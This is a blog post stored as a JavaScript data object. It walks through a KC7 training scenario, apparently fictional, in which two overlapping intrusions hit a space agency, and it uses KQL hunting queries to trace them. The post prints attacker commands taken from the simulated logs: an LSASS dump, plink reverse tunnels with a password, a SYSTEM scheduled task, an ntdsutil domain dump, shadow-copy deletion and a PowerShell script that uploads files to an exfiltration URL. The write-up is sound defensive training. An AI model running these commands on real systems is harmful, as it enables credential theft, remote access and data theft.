window.PL1_POSTS.push({
  slug: "sunlands-sasa-space-investigation-writeup",
  title: "Uncovering an espionage campaign in an aeronautics government agency",
  subtitle: "Unwinding two overlapping intrusions: a noisy energy-grid phishing campaign on one side, and an espionage team staging rocket secrets on the other.",
  date: "2026-12-18",
  readTime: "15 min read",
  category: ["KC7", "WRITE-UP"],
  mitre: ["T1566.002", "T1189", "T1003.001", "T1003.003", "T1053.005", "T1572", "T1560.001", "T1041"],
  summary: "Walkthrough of the Aeronautics and Space Administration dual-intrusion: a noisy energy-grid phishing campaign and an espionage team staging rocket secrets simultaneously",
  sections: [
    {
      id: "two-overlapping-intrusions",
      heading: "Two overlapping intrusions",
      blocks: [
        {
          type: "p",
          text: "This KC7 scenario puts you inside the **Sunlands Aeronautics and Space Administration** (`space.gov.su`), a 1,500-employee government agency heading into the International Space Summit. Rocket research and executive files are on the line, and online chatter is already blaming **Luneria States** before you even open a table."
        },
        {
          type: "p",
          text: "Once you start pulling telemetry, it becomes clear pretty fast that **two separate intrusions are happening at the same time**. One crew is pushing energy-grid phishing lures that eventually roll into destructive cleanup commands. A second crew hijacks the summit website to land on Intern workstations, moves onto the Domain Controller, and stages executive archives. Separating those two stories early will help you better understand what's going on during both intrusions."
        }
      ]
    },
    {
      id: "energy-grid-phishing",
      heading: "Cutting through alert noise on the energy-grid phish",
      blocks: [
        {
          type: "p",
          text: "Opening `SecurityAlerts` immediately throws a wall of high-severity `HOST` alerts at you for totally normal Windows binaries like `wordpad.exe`, `bcdedit.exe`, `lsass.exe`, and `*.exe.mui`. Rather than reading a thousand binary alerts one by one, I stripped out `.exe` hits and searched for energy/grid keywords to see if any actual documents got caught. That dropped 1,030 rows straight down to 14 quarantine alerts:"
        },
        {
          type: "code",
          language: "kql",
          title: "01_alerts_and_phishing_pivot.kql",
          code: `// Strip benign Windows .exe alert noise
SecurityAlerts
| where description has_any ("energy", "grid", "blueprint", "solar", "power", "sunlands")
   or (alert_type == "HOST" and not(description has ".exe"))
| project timestamp, alert_type, severity, description
| order by timestamp asc`
        },
        {
          type: "p",
          text: "Right in that short list at `2123-07-19 15:36:13Z` is **`NKIG-DESKTOP`** quarantining **`EnergyGrid-Blueprints.docx`**. Looking up `NKIG-DESKTOP` in `Employees` ties it to Intern **Monica Aguila** (`moaguila`, `10.10.3.181`, `monica_aguila@space.gov.su`)."
        },
        {
          type: "p",
          text: "From there, tracing the delivery is straightforward. Ten minutes before the alert (`15:25:51Z`), an email arrived from `urgent@verizon.com` with `reply_to` set to `energygrid@protonmail.com` and a link to `http://renewablesolutionsgriddefender.com/images/search/public/EnergyGrid-Blueprints.docx`. `OutboundNetworkEvents` shows `10.10.3.181` fetching it at `15:35:09Z`, and `FileCreationEvents` shows **`Edge.exe`** saving `C:\\Users\\moaguila\\Downloads\\EnergyGrid-Blueprints.docx` at `15:35:25Z`, less than a minute before quarantine fired."
        },
        {
          type: "p",
          text: "Stopping at that single filename or domain would miss most of the wave, so I pivoted two hops in `PassiveDns` from `renewablesolutionsgriddefender.com`. That opened up 10 shared IPs and 11 lookalike domains (like `renewablesolutions-powergrid.com`, `energycorp-powergrid.com`, and `griddefenderpowergrid.com`) to pull every affected user I ran this KQL:"
        },
        {
          type: "code",
          language: "kql",
          title: "02_scope_energy_grid_infra.kql",
          code: `// Expand delivery domain via PassiveDns -> all downloads and employees
let q_ips = PassiveDns | where domain == "renewablesolutionsgriddefender.com" | distinct ip;
let q_doms = PassiveDns | where ip in (q_ips) | distinct domain;
OutboundNetworkEvents
| extend host = tostring(parse_url(url).Host)
| where host in (q_doms)
| extend fname = tostring(split(tostring(parse_url(url).Path), "/")[-1])
| join kind=leftouter (Employees | project ip_addr, name, username, role, hostname) on $left.src_ip == $right.ip_addr
| project timestamp, name, role, hostname, host, fname
| order by timestamp asc`
        },
        {
          type: "p",
          text: "Across those 11 domains, 39 employees downloaded 5 unique lure files (matching `FileCreationEvents` one-for-one). **`GridDefender_Technical_Doc.xlsx`** actually led the pack with 13 downloads, ahead of `RenewableEnergy-Secrets.lnk` (11), `EnergyGrid-Blueprints.docx` (7), `EnergyCybersecurity_Report.xlsx` (5), and `PowerGrid_Security_Report.pdf` (3)."
        },
        {
          type: "p",
          text: "`Intern` was the most targeted role (9 employees), and sorting ascending puts patient zero three days earlier than Monica's alert: **Wilbert Wiemer** (`wiwiemer`, `Government Liason`, `B6MB-MACHINE`) pulling `EnergyCybersecurity_Report.xlsx` at `2123-07-16 09:10:07Z`. Starting `2123-07-15`, that same energy crew ran `net group \"Domain Admins\" /domain` and `netstat -aon` across 35 hosts, then came back on `2123-08-02` to wipe shadow copies and event logs (`vssadmin.exe delete shadows /All /Quiet`, `wevtutil.exe`, `bcdedit.exe`, `wbadmin.exe`) on 21 hosts."
        }
      ]
    },
    {
      id: "space-summit-watering-hole",
      heading: "Compromised Space Summit and the .lu cluster",
      blocks: [
        {
          type: "p",
          text: "With the phishing wave mapped out, the `.lu` domains in `PassiveDns` were hard to ignore: 19 space-themed `.lu` domains (`satellite-space.lu`, `space-rocket.lu`, `celestial-rocket.lu`, `orbitrocket.lu`, and similar) sharing 16 IPs with 22 matching `.info` domains (`satellitespace.info`, `solarcelestial.info`, `orbit-celestial.info`, etc.). With Luneria States already taking the blame publicly, seeing `.lu` plastered everywhere felt a little too convenient."
        },
        {
          type: "p",
          text: "At first I searched `Email` and `OutboundNetworkEvents` for `has \"summit\"` and got zero hits, which threw me off for a minute. Switching to `contains \"summit\"` lit up 961 rows across 428 IPs pointing to `intlspacesummit2123.info`. That domain is missing from `PassiveDns` entirely, so reading the raw `?redirect=` query strings in `OutboundNetworkEvents` was the only way to connect the summit site to the `.lu` and `.info` cluster:"
        },
        {
          type: "code",
          language: "kql",
          title: "03_summit_watering_hole_redirects.kql",
          code: `// Read full URLs for redirects from the summit site into lure downloads
let lu_doms = PassiveDns | where domain endswith ".lu" and domain != "apps.lu" | distinct domain;
let lu_ips = PassiveDns | where domain in (lu_doms) | distinct ip;
let cluster = PassiveDns | where ip in (lu_ips) | distinct domain;
OutboundNetworkEvents
| where url contains "intlspacesummit2123.info?redirect="
| extend target = tostring(parse_url(url).["Query Parameters"].redirect)
| where target in (cluster)
| project timestamp, src_ip, target, url
| order by timestamp asc`
        },
        {
          type: "p",
          text: "Anyone visiting the summit page got bounced through URLs like `https://intlspacesummit2123.info?redirect=satellitespace.info` and `https://intlspacesummit2123.info?redirect=satellite-space.lu`, then pulled one of four lures: `AsteroidMiningBrief.ppt`, `LunarBaseProject.pdf`, `SpaceInvestmentProjections.xlsx`, or `SpaceportProposal.docx`. **`AsteroidMiningBrief.ppt`** was the top lure either way you slice it (13 downloads from `.lu` alone, 23 across the full 41-domain cluster)."
        },
        {
          type: "callout",
          variant: "warning",
          label: "KQL HAS VS CONTAINS",
          text: "Two `has` queries silently returned zero rows here: `has \"summit\"` misses `intlspacesummit2123.info` because the whole domain is glued together as one token, and `result has \"Fail\"` misses `\"Failed Login\"` for the same reason. When a keyword hunt comes back suspiciously empty, test `contains` or check the exact field values first."
        }
      ]
    },
    {
      id: "intern-footholds-and-dc-dump",
      heading: "From intern laptops to Domain Admin",
      blocks: [
        {
          type: "p",
          text: "Checking `FileCreationEvents` and `ProcessEvents` across the summit visitors turned up the exact same footprint on 61 hosts, every single one belonging to an **`Intern`**. They dropped a typoed `C:\\ProgramData\\Windows\\UFO\\dlllhost.exe` (triple `l`) and `C:\\ProgramData\\Microsoft\\astroid.bat`, dumped LSASS, ran quick local recon, and opened a reverse SSH tunnel with `plink.exe`:"
        },
        {
          type: "code",
          language: "text",
          title: "04_intern_post_exploit_sequence.txt",
          code: `// Earliest LSASS dump (2123-07-01 14:57:14Z)
rundll32.exe C:\\Windows\\System32\\comsvc.dll, Minidump 552 C:\\Windows\\Temp\\host.dmp full

// Earliest discovery command (OWQK-MACHINE / zamcclard, 2123-07-01 15:00:26Z)
nbtstat -n
ipconfig /all
nbtstat -s

// Reverse SSH tunnel (earliest 2123-07-01 15:47:50Z on CLWS-MACHINE / schollendonner)
"powershell.exe" /c echo y | plink.exe -N -T -R 0.0.0.0:1251:127.0.0.1:3389 166.127.104.95 -P 22 -l forward -pw Aliens!:D -no-antispoof`
        },
        {
          type: "p",
          text: "The earliest discovery commands ran on **`OWQK-MACHINE`** (`zamcclard`, Zane Mcclard) at `2123-07-01 15:00:26Z`, and all 61 initial `plink.exe` tunnels shared the password **`Aliens!:D`**. Funny timeline quirk on hosts like `OWQK-MACHINE`: the LSASS dump and recon (`15:00Z` to `15:04Z`) actually show up **before** the logged summit-redirect download (`16:28Z`). Classic reminder that a simulated download timestamp isn't always the clean start of a host's timeline."
        },
        {
          type: "p",
          text: "Next I wanted to know when persistence kicked in. Grouping `ProcessEvents` by `process_name` across those 61 Intern boxes between `2123-07-01` and `2123-07-19` (so IP churn couldn't hide anything) came up empty for early persistence. Instead, fleet-wide startup tasks only rolled out on **`2123-07-19T12:00:03Z`** through `14:59:52Z`, once the actor already had admin access. Across all 1,500 hosts (`Senior Intern` and `Government Liason` tied at 175 each, ahead of 167 `Intern` boxes), they fetched `plink.exe` via `powershell.exe curl -o C:\\ProgramData\\plink.exe` and created this `SYSTEM` startup task:"
        },
        {
          type: "code",
          language: "text",
          title: "05_fleet_persistence_task.txt",
          code: `schtasks /create /sc onstart /RU "SYSTEM" /tn "\\Microsoft\\Windows\\Management\\Force" /TR "cmd.exe echo y | C:\\ProgramData\\plink.exe 220.48.128.191 -P 443 -C -N -R 0.0.0.0:4455:127.0.0.1:3389 -l \\"astr311a\\" -pw \\"Aliens!:D\\" /F"`
        },
        {
          type: "p",
          text: "Look at the username in that task: `-l \"astr311a\"`. That's the first real crack in the Luneria States narrative."
        },
        {
          type: "p",
          text: "Backing up three days to see how they got that level of access in the first place, `AuthenticationEvents` for `DOMAIN_CONTROLLER_SERVER` only contains **one** login in the whole dataset: on `2123-07-16 16:23:20Z`, **`10.10.0.236`** (**`B2R8-LAPTOP`**, Intern **David Cusack**, `dacusack`, first compromised on `2123-07-02`) RDP'd in as **`jeburbage_domain_admin`**. The logs don't capture the exact moment his password was cracked, only the `Minidump` and `plink.exe` trail on David's box beforehand. Three days later on `2123-07-19`, `DOMAIN_CONTROLLER_SERVER` ran three commands under `jeburbage_domain_admin`: clearing `C:\\Windows\\Temp\\Ntds_dit` (`12:08:18Z`), recreating it (`12:39:06Z`), and dumping Active Directory with `ntdsutil \"activate instance ntds\" ifm \"create full c:\\windows\\temp\\4\" quit quit` at **`2123-07-19T13:43:24Z`**."
        },
        {
          type: "code",
          language: "kql",
          title: "06_lateral_movement_and_dc_dump.kql",
          code: `// Single login on DOMAIN_CONTROLLER_SERVER
AuthenticationEvents
| where hostname == "DOMAIN_CONTROLLER_SERVER"
| project timestamp, src_ip, username, result, description

// Failed logins (note: has "Fail" misses "Failed Login")
AuthenticationEvents
| where result == "Failed Login"
| summarize fails = count(), targets = dcount(hostname), users = make_set(username, 5) by src_ip
| order by fails desc
| take 10`
        },
        {
          type: "p",
          text: "Using `result == \"Failed Login\"` immediately drops `10.10.0.236` (`B2R8-LAPTOP`) at #1 with **339 failed logins across 287 hosts** between `2123-07-19` and `2123-07-28`. Once they dumped the domain, they sprayed role-based `*_local_admin` accounts (`itspec_local_admin`, `direofoper_local_admin`, `chieeneroffi_local_admin`, `chiescie_local_admin`, and others) all over the agency."
        }
      ]
    },
    {
      id: "executive-staging-and-false-flag",
      heading: "Stolen executive archives, decoded PowerShell, and the false flag",
      blocks: [
        {
          type: "p",
          text: "To hunt for exfiltration, I checked `FileCreationEvents` for archives created from `2123-07-15` onward. That narrowed straight down to two executive machines where `winrar.exe` packed **`C:\\Users\\Public\\Documents\\s3cr3ts\\snlnds_s3cr3ts.rar`**: **`MEMM-DESKTOP`** (**Rea Sunshine**, `resunshine`, Chief Administrator) at `2123-07-19 12:01:29Z`, and **`QT2K-LAPTOP`** (**Willa Itblend**, `wiitblend`, Chief Technology Officer) at `2123-07-19 12:21:45Z`. There isn't a logged hop directly connecting `DOMAIN_CONTROLLER_SERVER` to either executive machine, though the timing lines up right inside the `2123-07-19` admin takeover window."
        },
        {
          type: "p",
          text: "Both boxes then fired an obfuscated `-enc` PowerShell command (`12:19:20Z` on `QT2K-LAPTOP`, `13:50:02Z` on `MEMM-DESKTOP`) hiding a decimal-char-array `IEX` loader inside Base64. Decoding it gives the upload script:"
        },
        {
          type: "code",
          language: "powershell",
          title: "07_decoded_exfil_script.ps1",
          code: `$sourcePath = 'C:\\Users\\Public\\Documents\\s3cr3ts\\'
$destinationURL = 'http://spaceresearch.as/exfil/'

$files = Get-ChildItem -Path $sourcePath -File -Recurse

foreach ($file in $files) {
    $filePath = $file.FullName
    $destination = $destinationURL + $file.Name
    Invoke-RestMethod -Uri $destination -Method Post -InFile $filePath
}`
        },
        {
          type: "callout",
          variant: "note",
          label: "BREAKING THE FALSE FLAG",
          text: "The loud `.lu` domains in `PassiveDns` point straight at **Luneria States**, which looks suspiciously convenient when media noise is already blaming them. Inside the actual host artifacts, though, the fleet `schtasks` login uses `-l \"astr311a\"` and the executive exfil script targets **`spaceresearch.as`**, pointing right back at **Astrella Republic**. (One honest caveat: `spaceresearch.as` never appears in `OutboundNetworkEvents` or `PassiveDns`, so the logs prove the **intended** HTTP POST rather than confirming the transfer completed.)"
        },
        {
          type: "table",
          headers: ["Track", "Initial Access", "Pivot / Tooling", "Impact"],
          rows: [
            ["Energy-grid phishing", "Emails (`urgent@verizon.com` / `energygrid@protonmail.com`) -> 11 domains (39 downloaders, 5 files)", "`Edge.exe` downloads -> `net group \"Domain Admins\" /domain`, `netstat -aon` (35 hosts)", "`vssadmin delete shadows`, `wevtutil`, `bcdedit`, `wbadmin` on 21 hosts (`2123-08-02`)"],
            ["Astrella espionage", "`intlspacesummit2123.info?redirect=` -> 41 `.lu`/`.info` domains (61 `Intern` hosts)", "`dlllhost.exe`, `astroid.bat`, `Minidump`, `plink.exe` (`Aliens!:D`), `dacusack` -> `jeburbage_domain_admin` -> `ntdsutil` (`2123-07-19`)", "Fleet-wide `schtasks` (`astr311a`) + `snlnds_s3cr3ts.rar` staged for `http://spaceresearch.as/exfil/` (no confirming network log)"]
          ]
        },
        {
          type: "p",
          text: "I really liked this dataset because it punishes lazy pivots. Stopping at the `.lu` domains gets you fooled by the Luneria false flag, and forgetting to check `contains` when `has` comes back empty hides both the watering hole and the password spraying trail. Reading the full redirect URLs and decoding that last Base64 payload flipped the entire conclusion."
        }
      ]
    }
  ]
});
